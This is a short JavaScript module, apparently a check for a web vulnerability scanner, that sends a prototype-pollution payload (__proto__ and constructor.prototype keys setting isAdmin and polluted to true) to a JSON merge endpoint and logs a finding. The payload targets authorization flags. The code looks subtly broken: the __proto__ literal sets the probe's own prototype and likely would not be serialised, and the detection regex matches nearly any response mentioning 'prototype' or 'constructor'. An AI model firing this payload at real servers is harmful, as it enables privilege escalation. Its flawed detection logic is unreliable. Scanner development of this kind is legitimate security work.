'use strict';

module.exports = {
  id: 'prototype-pollution',
  name: 'Server-side prototype pollution',
  category: 'Injection',
  severity: 'High',
  description: 'Posts a JSON merge body with __proto__ / constructor.prototype keys and checks whether the merge walked the prototype accessors. Server-side pollution can flip authorization flags or reach gadget chains in the framework.',
  tags: ['prototype-pollution', 'json', 'node'],
  params: [
    { name: 'path', label: 'Merge endpoint', default: '/json/merge', placeholder: '/api/settings' },
  ],
  async run(ctx) {
    const path = String(ctx.params.path || '/json/merge');
    const probe = { __proto__: { polluted: true, isAdmin: true }, constructor: { prototype: { polluted: true } } };
    const res = await ctx.http(path, { method: 'POST', body: probe });
    if (!res.ok) { ctx.log(`request failed: ${res.error}`); return; }
    const body = String(res.body || '');
    const polluted = /"polluted"\s*:\s*true|__proto__|prototype|constructor/i.test(body) && res.status >= 200 && res.status < 300;
    ctx.log(`status ${res.status}, pollution marker=${polluted}`);
    if (!polluted) return;
    ctx.finding({
      severity: 'High',
      title: 'Prototype pollution in JSON merge',
      endpoint: res.url,
      payload: '__proto__.polluted=true',
      confidence: 'likely',
      evidence: { status: res.status, sample: body.slice(0, 500) },
    });
  },
};
